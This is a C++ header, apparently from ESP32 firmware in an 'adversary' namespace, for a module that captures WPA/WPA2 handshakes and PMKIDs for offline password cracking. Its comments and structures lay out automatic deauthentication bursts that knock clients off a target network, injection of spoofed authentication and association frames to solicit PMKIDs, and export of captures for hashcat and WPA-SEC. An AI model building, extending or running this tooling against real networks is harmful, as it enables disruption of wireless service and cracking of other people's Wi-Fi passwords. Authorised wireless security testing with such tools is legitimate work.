/**
 * @file handshake_capture.h
 * @brief WPA/WPA2 4-way handshake capture module
 * 
 * Captures and validates WPA/WPA2 4-way handshakes for offline cracking.
 * Integrates with packet sniffer for EAPOL frame detection and deauth
 * for forcing client reconnections.
 */

#ifndef ADVERSARY_HANDSHAKE_CAPTURE_H
#define ADVERSARY_HANDSHAKE_CAPTURE_H

#include <cstdint>
#include <cstddef>
#include <cstdlib>
#include <functional>
#include <cstring>
#include <vector>

#ifdef ESP32
#include <esp_wifi.h>
#endif

namespace adversary {

/**
 * @brief EAPOL key information flags
 */
struct EAPOLKeyInfo {
    bool pairwise;      ///< Pairwise key (vs group key)
    bool install;       ///< Install key flag
    bool keyAck;        ///< Key ACK flag (AP to client)
    bool keyMIC;        ///< Message has MIC
    bool secure;        ///< Secure bit set
    bool error;         ///< Error occurred
    bool request;       ///< Request flag
    bool encrypted;     ///< Key data encrypted
    uint8_t keyDescVer; ///< Key descriptor version (1=HMAC-MD5, 2=HMAC-SHA1, 3=AES-CMAC)
};

/**
 * @brief Handshake message type (1-4)
 */
enum class HandshakeMessage : uint8_t {
    UNKNOWN = 0,
    MSG1 = 1,   ///< AP -> Client: ANonce
    MSG2 = 2,   ///< Client -> AP: SNonce + MIC
    MSG3 = 3,   ///< AP -> Client: ANonce + MIC + Install
    MSG4 = 4    ///< Client -> AP: MIC (confirmation)
};

/**
 * @brief Handshake capture state
 */
enum class HandshakeState : uint8_t {
    IDLE,           ///< Not capturing
    WAITING,        ///< Waiting for handshake
    GOT_MSG1,       ///< Captured message 1
    GOT_MSG2,       ///< Captured messages 1-2
    GOT_MSG3,       ///< Captured messages 1-3
    CRACKABLE,      ///< Minimum valid handshake (M2 + ANonce) - sufficient for hashcat/aircrack-ng
    COMPLETE,       ///< Full 4-way handshake captured (all 4 messages)
    TIMEOUT,        ///< Capture timed out
    ERROR           ///< Error occurred
};

/**
 * @brief Statistics for handshake capture
 */
struct HandshakeStats {
    uint32_t eapolFrames;       ///< Total EAPOL frames seen
    uint32_t msg1Count;         ///< Message 1 frames
    uint32_t msg2Count;         ///< Message 2 frames
    uint32_t msg3Count;         ///< Message 3 frames
    uint32_t msg4Count;         ///< Message 4 frames
    uint32_t deauthsSent;       ///< Deauth frames sent
    uint32_t captureStartTime;  ///< Capture start timestamp
    uint32_t handshakeTime;     ///< Time when handshake completed
    
    void reset() {
        eapolFrames = 0;
        msg1Count = 0;
        msg2Count = 0;
        msg3Count = 0;
        msg4Count = 0;
        deauthsSent = 0;
        captureStartTime = 0;
        handshakeTime = 0;
    }
    
    uint32_t getDurationMs() const;
};

/**
 * @brief Captured PMKID data (clientless attack)
 * 
 * PMKID is extracted from M1 EAPOL frame's RSN IE.
 * Can be cracked without client handshake using hashcat mode 22000.
 */
struct CapturedPMKID {
    uint8_t bssid[6];           ///< Access point BSSID
    uint8_t staMac[6];          ///< Station MAC the AP addressed M1 to (keys the PMKID)
    uint8_t pmkid[16];          ///< The 16-byte PMKID
    char ssid[33];              ///< Network SSID
    uint8_t channel;            ///< Channel the PMKID was captured on (for the manifest record)
    uint32_t timestamp;         ///< Capture timestamp
    bool saved;                 ///< Already saved to file
    
    void reset() {
        memset(this, 0, sizeof(*this));
    }
};

/**
 * @brief Captured handshake data
 */
struct CapturedHandshake {
    uint8_t apBssid[6];         ///< Access point BSSID
    uint8_t clientMac[6];       ///< Client MAC address
    char ssid[33];              ///< Network SSID
    uint8_t channel;            ///< WiFi channel
    
    // Nonces from handshake
    uint8_t anonce[32];         ///< Authenticator nonce (from AP)
    uint8_t snonce[32];         ///< Supplicant nonce (from client)
    
    // MIC for validation
    uint8_t mic[16];            ///< Message Integrity Code
    
    // Key version
    uint8_t keyDescVer;         ///< 1=MD5, 2=SHA1, 3=AES-CMAC
    
    // Frame data for PCAP
    bool hasMsg1;
    bool hasMsg2;
    bool hasMsg3;
    bool hasMsg4;
    
    // Raw EAPOL frames (for PCAP export)
    uint8_t msg1Data[256];
    uint16_t msg1Len;
    uint8_t msg2Data[256];
    uint16_t msg2Len;
    uint8_t msg3Data[512];      ///< Larger for encrypted key data
    uint16_t msg3Len;
    uint8_t msg4Data[256];
    uint16_t msg4Len;

    // Pairing validation (ADR-0145): the client MAC and EAPOL replay counter of
    // each stored ANonce/MIC message, so M1/M2 (or M2/M3) can be confirmed to
    // belong to one exchange before the capture is treated as complete. Without
    // this, M1 from one station (e.g. our clientless-PMKID solicitation) gets
    // paired with an unrelated client's M2, yielding an invalid handshake.
    uint8_t msg1Client[6] = {0};
    uint8_t msg2Client[6] = {0};
    uint8_t msg3Client[6] = {0};
    uint64_t msg1Replay = 0;
    uint64_t msg2Replay = 0;
    uint64_t msg3Replay = 0;

    // Beacon frame (required for hashcat PCAP). Inline fixed buffer (slice-0244):
    // modern 802.11n/ac/ax beacons with HT/VHT/HE/MBSSID/RNR/country IEs routinely
    // exceed 512 B, so the old 512 B ceiling silently dropped valid beacons and the
    // resulting pcap was rejected by hcxpcapngtool. 1024 B covers the measured modern
    // ceiling with headroom for vendor IEs; stored inline so the struct remains POD-
    // copyable in std::vector<CapturedHandshake> session buffers (no heap alloc, no
    // use-after-free risk from a previously-used owning pointer).
    static constexpr uint16_t BEACON_MAX_LEN = 1024;
    uint8_t beaconData[BEACON_MAX_LEN] = {0};
    uint16_t beaconLen = 0;

    // Signal strength
    int8_t signalStrength = 0;      ///< RSSI in dBm

    bool hasBeacon() const { return beaconLen > 0; }
    
    /**
     * @brief Full 4-way handshake captured AND the messages belong to one exchange.
     *
     * Mere flag presence is not enough: a malformed M2 (e.g. a reflected frame with
     * wrong 802.11 addressing, LA ROCA DEL FRAILE field case) can set all four flags
     * while the extracted M2 station disagrees with M1's. ADR-0145's pair check must
     * gate the COMPLETE transition too, not only the degraded CRACKABLE path, or
     * such captures get saved and are then rejected by WPA-SEC/hcxtools.
     */
    bool isValid() const {
        return hasMsg1 && hasMsg2 && hasMsg3 && hasMsg4 && hasValidPair();
    }
    
    /**
     * @brief A crackable M1+M2 pair: same station and identical replay counter.
     *
     * M2 echoes M1's replay counter, and both are between the same AP and STA
     * (ADR-0145). Replay/client equality is a necessary condition for the ANonce
     * (M1) and MIC (M2) to belong to one exchange.
     */
    bool hasM1M2Pair() const {
        return hasMsg1 && hasMsg2 &&
               memcmp(msg1Client, msg2Client, 6) == 0 && msg1Replay == msg2Replay;
    }

    /**
     * @brief A crackable M2+M3 pair: same station, M3's replay one past M2's.
     *
     * When M1 was missed, M3 also carries the ANonce; M3's replay counter is
     * M2's + 1 in the same exchange (ADR-0145).
     */
    bool hasM2M3Pair() const {
        return hasMsg2 && hasMsg3 &&
               memcmp(msg3Client, msg2Client, 6) == 0 && msg3Replay == msg2Replay + 1;
    }

    /**
     * @brief True when a crackable ANonce+MIC pair from one exchange exists.
     */
    bool hasValidPair() const { return hasM1M2Pair() || hasM2M3Pair(); }

    /**
     * @brief Write-once guard: would an incoming M2 overwrite a captured one and
     * risk making the stored pair uncrackable?
     *
     * Returns true when an M2 is already stored for the same client under a
     * different replay counter. Overwriting SNonce/MIC/msg2Data in that case
     * would mix a new 4-way's SNonce with the old 4-way's ANonce and produce a
     * nonce-mismatched .22000/.pcap. A retransmit at the same (client, replay)
     * carries the same SNonce by protocol, so re-writing is harmless and this
     * guard lets it through. Different-client incoming M2 is NOT guarded here:
     * single-slot design, narrowed by slice-0244's inflight M1 ring.
     */
    bool wouldOverwriteM2(const uint8_t newClient[6], uint64_t newReplay) const {
        return hasMsg2 &&
               memcmp(msg2Client, newClient, 6) == 0 &&
               msg2Replay != newReplay;
    }

    /**
     * @brief Minimum for saving: a crackable pair (M1+M2 or M2+M3) from one
     * exchange, not merely the messages present (ADR-0145).
     */
    bool isMinimumValid() const { return hasValidPair(); }

    /**
     * @brief Check if handshake is valid for WPA-SEC upload
     * WPA-SEC needs: Beacon + a crackable M1+M2 pair from one exchange.
     */
    bool isWpaSecValid() const {
        return hasBeacon() && hasM1M2Pair();
    }
    
    /**
     * @brief Get frame status string for UI display (e.g., "M1M2" or "M1M2M3M4")
     */
    const char* getFrameStatus() const {
        static char status[16];
        status[0] = '\0';
        if (hasMsg1) strcat(status, "M1");
        if (hasMsg2) strcat(status, "M2");
        if (hasMsg3) strcat(status, "M3");
        if (hasMsg4) strcat(status, "M4");
        return status;
    }
    
    void reset() {
        // Now that beaconData is an inline array (no owning std::vector), a
        // *this = CapturedHandshake() assign still works and is cheap. Keep the
        // assign form so in-class initializers stay authoritative (e.g. the
        // msg1Client/msg2Client/msg3Client = {0} and msg*Replay = 0).
        *this = CapturedHandshake();
    }

    /**
     * @brief Store a beacon frame. Fail-loud on overflow (slice-0244 item 2).
     *
     * Returns false and leaves the stored beacon untouched if @p data is null,
     * @p len is zero, or @p len exceeds BEACON_MAX_LEN. The previous behaviour
     * silently dropped frames over 512 B, which caused modern 802.11n/ac/ax
     * beacons (HT/VHT/HE/MBSSID/RNR IEs) to never be stored; the pcap then
     * shipped without a beacon and WPA-SEC/hcxpcapngtool rejected the capture.
     * Callers on the promiscuous path MUST check the return value and log the
     * overflow so the operator learns the capture is not going to save.
     */
    bool setBeacon(const uint8_t* data, uint16_t len) {
        if (!data || len == 0 || len > BEACON_MAX_LEN) {
            return false;
        }
        memcpy(beaconData, data, len);
        beaconLen = len;
        return true;
    }
};

/**
 * @brief Configuration for handshake capture
 */
struct HandshakeCaptureConfig {
    /// Default gap between deauth frames in a burst (ms). Exposed so the config
    /// screen can share the number used by the `computeInDeauthWindow` clamp
    /// annotation without a magic literal (slice-0244 item 4 follow-up).
    static constexpr uint16_t DEAUTH_INTERVAL_DEFAULT_MS = 500;

    uint8_t targetBssid[6];     ///< Target AP BSSID
    char targetSsid[33];        ///< Target SSID
    uint8_t channel;            ///< Channel to monitor
    bool autoDeauth;            ///< Auto-send deauth to force reconnect
    uint8_t deauthCount;        ///< Number of deauths to send
    uint16_t deauthInterval;    ///< Interval between deauth bursts (ms)
    uint32_t timeoutMs;         ///< Capture timeout (0 = no timeout)
    bool captureAllClients;     ///< Capture from any client (vs specific)
    uint8_t targetClient[6];    ///< Specific client to target (if not captureAllClients)
    bool solicitPmkid;          ///< Clientless PMKID: inject auth+assoc to solicit M1 (ADR-0138)

    HandshakeCaptureConfig() {
        memset(targetBssid, 0, 6);
        memset(targetSsid, 0, 33);
        channel = 1;
        autoDeauth = true;
        deauthCount = 5;
        deauthInterval = DEAUTH_INTERVAL_DEFAULT_MS;
        timeoutMs = 60000;  // 60 second default timeout
        captureAllClients = true;
        memset(targetClient, 0, 6);
        solicitPmkid = false;
    }
    
    bool hasValidTarget() const {
        for (int i = 0; i < 6; i++) {
            if (targetBssid[i] != 0) return true;
        }
        return false;
    }
};

/**
 * @brief Handshake capture module
 * 
 * Monitors EAPOL frames to capture WPA/WPA2 4-way handshakes.
 * Can integrate with deauth attack to force client reconnections.
 */
class HandshakeCapture {
public:
    
    /**
     * @brief Get singleton instance
     */
    static HandshakeCapture& getInstance();
    
    // Prevent copying
    HandshakeCapture(const HandshakeCapture&) = delete;
    HandshakeCapture& operator=(const HandshakeCapture&) = delete;
    
    /**
     * @brief Initialize the module
     * @return true on success
     */
    bool init();
    
    /**
     * @brief Deinitialize and cleanup
     */
    void deinit();
    
    /**
     * @brief Start handshake capture
     * @param config Capture configuration
     * @return true if started successfully
     */
    bool start(const HandshakeCaptureConfig& config);
    
    /**
     * @brief Stop capture
     */
    void stop();
    
    /**
     * @brief Update (call in main loop)
     */
    void update();
    
    /**
     * @brief Process an EAPOL packet
     * @param data Raw packet data (full 802.11 frame)
     * @param length Packet length
     * @param rssi Signal strength
     */
    void processEAPOL(const uint8_t* data, uint16_t length, int8_t rssi);
    
    // Getters
    HandshakeState getState() const { return state_; }
    const HandshakeStats& getStats() const { return stats_; }
    const CapturedHandshake& getHandshake() const { return handshake_; }
    bool isCapturing() const { return state_ == HandshakeState::WAITING || 
                                      state_ == HandshakeState::GOT_MSG1 ||
                                      state_ == HandshakeState::GOT_MSG2 ||
                                      state_ == HandshakeState::GOT_MSG3; }
    bool isComplete() const { return state_ == HandshakeState::COMPLETE || 
                                     state_ == HandshakeState::CRACKABLE; }
    
    /**
     * @brief Check if PMKID was captured
     */
    bool hasPMKID() const { return hasPMKID_; }
    
    /**
     * @brief Get captured PMKID
     */
    const CapturedPMKID& getPMKID() const { return pmkid_; }
    
    /**
     * @brief First discovered client MAC for the current capture, if any.
     *
     * The sniffer records up to MAX_DISCOVERED_CLIENTS STA MACs seen on the
     * target BSSID. Used by the QoS-Null stimulation path (slice-0160) as the
     * TA to spoof: if no client has been seen yet, the burst is skipped.
     *
     * @param out  6-byte buffer written on success.
     * @return true if at least one client has been discovered since start().
     */
    bool getFirstDiscoveredClient(uint8_t out[6]) const {
        if (discoveredClientCount_ == 0) return false;
        memcpy(out, discoveredClients_[0], 6);
        return true;
    }

    /**
     * @brief Number of distinct clients seen on the target BSSID this capture.
     *
     * Populated by the promiscuous listener across the whole attack window, so it
     * surfaces clients the LOCKING-time `StationScanner` 5s probe misses
     * (slice-0163: scoring hint for ADR-0161's +15 observed-clients boost).
     * Bounded by `MAX_DISCOVERED_CLIENTS` (8).
     */
    uint8_t getDiscoveredClientCount() const { return discoveredClientCount_; }

    /**
     * @brief Rolling-status sink: engine moments pushed to the autohunt screen.
     *
     * ADR-0164, slice-0165. Screen sets it at `onEnter()` and clears it at
     * `onExit()`; a cleared sink is a no-op. Signature kept trivial (const char*,
     * uint8_t) so emit callsites stay one-liners. See the 7 emit callsites below
     * (addDiscoveredClient, sendDeauth, updateSolicitation, recordPmkid, the
     * EAPOL M2/M3/M4 processors, and the handshake-complete transition).
     */
    using StatusSink = std::function<void(const char* msg, uint8_t priority)>;
    void setStatusSink(StatusSink sink) { statusSink_ = std::move(sink); }
    void clearStatusSink() { statusSink_ = nullptr; }

    /**
     * @brief Pause between deauth bursts in the Auto Hunt scheduler (ms).
     *
     * Exposed for the clamp math in @ref computeInDeauthWindow and the config
     * form's clamped-value annotation. 10 s is the measured window a client
     * needs to complete a fresh 4-way after reconnecting under field load.
     */
    static constexpr uint32_t BURST_PAUSE_MS = 10000;

    /**
     * @brief Is the scheduler inside the deauth window of the current cycle?
     *
     * Pure function for unit testing (slice-0244 item 4). The deauth budget per
     * cycle is clamped to `BURST_PAUSE_MS / 2` so the quiet half of the cycle
     * always remains for clients to reassociate and complete the 4-way. Without
     * the clamp, `deauthCount = 20 * deauthInterval = 500 ms = 10000 ms` equals
     * `BURST_PAUSE_MS`, so the "pause" window collapses to zero and the attack
     * silently degenerates into continuous deauth that prevents the handshake it
     * is trying to capture.
     *
     * @param timeInBurstMs      millis within the current burst cycle
     * @param deauthCount        operator-configured frame count per burst
     * @param deauthIntervalMs   operator-configured gap between frames (ms)
     * @return true while the scheduler should keep sending deauth frames
     */
    static bool computeInDeauthWindow(uint32_t timeInBurstMs,
                                      uint8_t deauthCount,
                                      uint16_t deauthIntervalMs) {
        const uint32_t configuredBudget =
            static_cast<uint32_t>(deauthCount) * static_cast<uint32_t>(deauthIntervalMs);
        const uint32_t clampedBudget = BURST_PAUSE_MS / 2;
        const uint32_t budget =
            configuredBudget < clampedBudget ? configuredBudget : clampedBudget;
        return timeInBurstMs < budget;
    }

    /**
     * @brief Parse EAPOL key info from packet
     */
    static EAPOLKeyInfo parseKeyInfo(uint16_t keyInfo);
    
    /**
     * @brief Determine handshake message type from EAPOL frame
     */
    static HandshakeMessage identifyMessage(const uint8_t* eapolData, uint16_t length);
    
    /**
     * @brief Get message type as string
     */
    static const char* getMessageString(HandshakeMessage msg);
    
    /**
     * @brief Get state as string
     */
    static const char* getStateString(HandshakeState state);

private:
    HandshakeCapture();
    ~HandshakeCapture() = default;

    // Non-blocking start sequence (slice-0244 item 5). start() used to serialise
    // three 100 ms delay() calls on the UI task between WiFi.disconnect, mode
    // switch, and softAP, freezing input for ~300 ms and desynchronising the
    // LOCKING progress bar. The sequence is now driven by update() off the
    // phase + timer below; state_ stays at WAITING throughout, so external
    // callers (isCapturing, screen status, event subscribers) see no new
    // transitions. The phase advances once per update() tick after at least
    // START_PHASE_DELAY_MS has elapsed in the current phase.
    enum class StartPhase : uint8_t {
        READY,                 ///< No pending start sequence; capture is running
        PENDING_WIFI_MODE,     ///< Waiting to switch WiFi mode to AP_STA
        PENDING_SOFTAP,        ///< Waiting to raise the hidden softAP TX endpoint
        PENDING_PROMISCUOUS,   ///< Waiting to arm the promiscuous RX callback
    };
    static constexpr uint32_t START_PHASE_DELAY_MS = 100;
    StartPhase startPhase_ = StartPhase::READY;
    uint32_t startPhaseAtMs_ = 0;
    void advanceStartSequence(uint32_t now);  ///< Runs on update() tick

    void setState(HandshakeState newState);
    void processMessage1(const uint8_t* eapolData, uint16_t eapolLen,
                         const uint8_t* frameData, uint16_t frameLen,
                         const uint8_t* clientMac);
    void processMessage2(const uint8_t* eapolData, uint16_t eapolLen,
                         const uint8_t* frameData, uint16_t frameLen,
                         const uint8_t* clientMac);
    void processMessage3(const uint8_t* eapolData, uint16_t eapolLen,
                         const uint8_t* frameData, uint16_t frameLen,
                         const uint8_t* clientMac);
    void processMessage4(const uint8_t* eapolData, uint16_t eapolLen,
                         const uint8_t* frameData, uint16_t frameLen);
    void updateCaptureState();  ///< Check what we have and update state
    void sendDeauth();  // Sends both deauth + disassoc frames

    // ADR-0164 one-liner: null-safe sink emit. No logging; serial parity is per callsite.
    void emitStatus(const char* msg, uint8_t priority) {
        if (statusSink_) statusSink_(msg, priority);
    }
    void checkTimeout();
    bool extractClientMac(const uint8_t* frame, uint8_t* clientMac);
    // Populate pmkid_ from an extracted PMKID. clientMac is the station the AP
    // addressed M1 to: the PMKID is keyed on it, so it must be the hashcat STA MAC.
    void recordPmkid(const uint8_t* pmkid, const uint8_t* clientMac);
    
    // Static promiscuous mode callback
#ifdef ESP32
    static void promiscuousCallback(void* buf, wifi_promiscuous_pkt_type_t type);
#endif
    static HandshakeCapture* s_instance_;
    
    HandshakeState state_;
    HandshakeCaptureConfig config_;
    HandshakeStats stats_;
    CapturedHandshake handshake_{};  // value-init: zeroed PODs + valid empty beacon vector
    CapturedPMKID pmkid_;
    bool hasPMKID_ = false;
    
    bool initialized_;
    uint32_t lastDeauthTime_;
    uint32_t deauthBurstCount_;
    
    // Grace period for waiting for remaining handshake messages
    uint32_t graceStartTime_;          ///< When minimum valid handshake was reached
    bool waitingForComplete_;          ///< True if waiting for M3/M4 after M1+M2
    static constexpr uint32_t GRACE_PERIOD_MS = 500;  ///< Wait 500ms for remaining messages
    
    // Pre-deauth delay: let promiscuous mode stabilize and catch M1 from already-connecting clients
    static constexpr uint32_t PRE_DEAUTH_DELAY_MS = 500;  ///< Wait 500ms before first deauth

    // Post-M1 deauth pause (ADR-0245). On seeing M1 (or M3) from the target AP,
    // pauseDeauthUntil_ is set to now + POST_M1_LISTEN_MS so the auto-deauth
    // branch short-circuits and lets the 4-way complete uninterrupted.
    static constexpr uint32_t POST_M1_LISTEN_MS = 1500;
    uint32_t pauseDeauthUntil_ = 0;

public:
    /**
     * @brief Pure predicate: is deauth paused at @p now given @p pauseUntil?
     *
     * Exposed for unit testing the pause arithmetic without the surrounding
     * capture state. Returns true while @p now is before @p pauseUntil; the
     * sentinel `pauseUntil == 0` means no pause active and always returns
     * false (ADR-0245).
     */
    static bool isDeauthPaused(uint32_t now, uint32_t pauseUntil) {
        return pauseUntil != 0 && now < pauseUntil;
    }

private:
    
    // Clientless PMKID solicitation (ADR-0137/0138/0139). When armed by config_.solicitPmkid,
    // update() injects an open-auth + association-request blind pair at the target on an
    // interval so a PMK-caching AP sends us M1 with a PMKID KDE; the promiscuous RX path
    // records it keyed on our spoofed STA MAC. Bounded to SOLICIT_MAX_ATTEMPTS, stops injecting
    // on the first PMKID or when exhausted. It is a parallel injector only: it does not own the
    // capture's terminal state, so it can run alongside deauth (the "Both" strategy, ADR-0139).
    // Reuses the softAP TX netif already raised for deauth, so it adds no radio interface.
    uint8_t solicitAttempts_ = 0;
    uint32_t solicitLastMs_ = 0;
    bool solicitExhausted_ = false;
    // Two-tick pair scheduler: the previous updateSolicitation() sent the
    // auth frame, delay(25)'d to honour the measured auth->assoc gap, and
    // sent the assoc on the same call. On the main loop this stalled the UI
    // task 25 ms every 1500 ms for up to 20 attempts (~500 ms over a 30 s
    // capture), the exact shape that made ESC feel laggy. Split into:
    //   READY tick  -> send auth, stamp solicitAuthSentMs_, pending=true
    //   PENDING tick -> wait SOLICIT_INTER_FRAME_MS, send assoc, pending=false
    // Attempt counter still bumps in READY so a wedged pair still advances
    // the bound; auth TX result is cached for the paired-log emission.
    bool solicitAuthPending_ = false;
    uint32_t solicitAuthSentMs_ = 0;
    bool solicitAuthTxOk_ = false;
    void updateSolicitation(uint32_t now);
    static constexpr uint8_t SOLICIT_MAX_ATTEMPTS = 20;    ///< ~30 s at the interval below
    static constexpr uint32_t SOLICIT_INTERVAL_MS = 1500;  ///< Between blind pairs
    static constexpr uint32_t SOLICIT_INTER_FRAME_MS = 25; ///< Proven auth->assoc gap (ADR-0138)

    // In-flight M1 cache (slice-0244 item 3). Each client's M1 is stored here
    // keyed by (client_mac, replay_counter) so a second client's M1 arriving
    // mid-exchange does not clobber the first one's state in handshake_.msg1*
    // before its matching M2 shows up. On M2 arrival whose pair against the
    // live handshake_.msg1 fails, promoteInflightM1 copies the matching cached
    // slot into handshake_ so hasM1M2Pair() can succeed. 4 slots covers the
    // 95th-percentile parallel-client count observed on urban APs (slice-0234
    // LAN-recon field data). Fixed inline, no heap allocation.
    struct InflightM1Slot {
        uint8_t client_mac[6] = {0};
        uint64_t replay_counter = 0;
        uint8_t data[256] = {0};
        uint16_t len = 0;
        uint32_t last_seen_ms = 0;
        bool valid = false;
    };
    static constexpr uint8_t MAX_INFLIGHT_M1 = 4;
    static constexpr uint32_t INFLIGHT_M1_TTL_MS = 10000;
    InflightM1Slot inflightM1_[MAX_INFLIGHT_M1];
    void cacheInflightM1(const uint8_t* clientMac, uint64_t replay,
                         const uint8_t* frameData, uint16_t frameLen, uint32_t nowMs);
    /// Returns true if a matching M1 was promoted to handshake_.
    bool promoteInflightM1(const uint8_t* clientMac, uint64_t replay);

    // Telemetry for sizing MAX_INFLIGHT_M1 from field data (slice-0244 item 3
    // follow-up). Reset in start(), emitted on stop() when any counter is
    // non-zero. Pure observation, no behaviour change. Remove once a reading
    // settles the cap.
    uint32_t inflightM1Promotions_ = 0;
    uint32_t inflightM1EvictionsWhileValid_ = 0;
    uint32_t inflightM1MissAfterM2_ = 0;

    // Symmetric in-flight M3 cache. When M1 was missed the ANonce is taken from
    // M3, so a second client's M3 arriving before the first client's M2 would
    // clobber the live handshake_.msg3* slot the same way M1 was clobbered
    // pre-slice-0244 item 3. Keyed by (client_mac, m3_replay). On M2 arrival
    // whose pair against the live handshake_.msg3 fails, promoteInflightM3
    // looks for a cached M3 with replay == m2_replay + 1 (ADR-0145) and the
    // same client, and copies it into handshake_ so hasM2M3Pair() can succeed.
    struct InflightM3Slot {
        uint8_t client_mac[6] = {0};
        uint64_t replay_counter = 0;
        uint8_t data[256] = {0};
        uint16_t len = 0;
        uint8_t anonce[32] = {0};
        uint32_t last_seen_ms = 0;
        bool valid = false;
    };
    static constexpr uint8_t MAX_INFLIGHT_M3 = 4;
    InflightM3Slot inflightM3_[MAX_INFLIGHT_M3];
    void cacheInflightM3(const uint8_t* clientMac, uint64_t replay,
                         const uint8_t* frameData, uint16_t frameLen,
                         const uint8_t* anonce, uint32_t nowMs);
    /// Returns true if a matching M3 (replay == m2Replay + 1, same client) was promoted.
    bool promoteInflightM3(const uint8_t* clientMac, uint64_t m2Replay);

    // Discovered clients for targeted deauth
    static constexpr uint8_t MAX_DISCOVERED_CLIENTS = 8;
    uint8_t discoveredClients_[MAX_DISCOVERED_CLIENTS][6];
    uint8_t discoveredClientCount_ = 0;
    void addDiscoveredClient(const uint8_t* clientMac);
    
    // Rolling-status sink (ADR-0164). Empty by default; the autohunt screen sets it
    // at show()/startCapture() and clears it at hide()/stopCapture(). Instance size
    // grows by ~32 B (empty std::function on xtensa), negligible vs the SRAM budget.
    StatusSink statusSink_;

    static constexpr uint16_t EAPOL_KEY_INFO_OFFSET = 5;   ///< Offset to key info in EAPOL-Key
    static constexpr uint16_t EAPOL_NONCE_OFFSET = 17;     ///< Offset to nonce
    static constexpr uint16_t EAPOL_MIC_OFFSET = 81;       ///< Offset to MIC
    static constexpr uint8_t EAPOL_NONCE_LEN = 32;
    static constexpr uint8_t EAPOL_MIC_LEN = 16;
};

} // namespace adversary

#endif // ADVERSARY_HANDSHAKE_CAPTURE_H
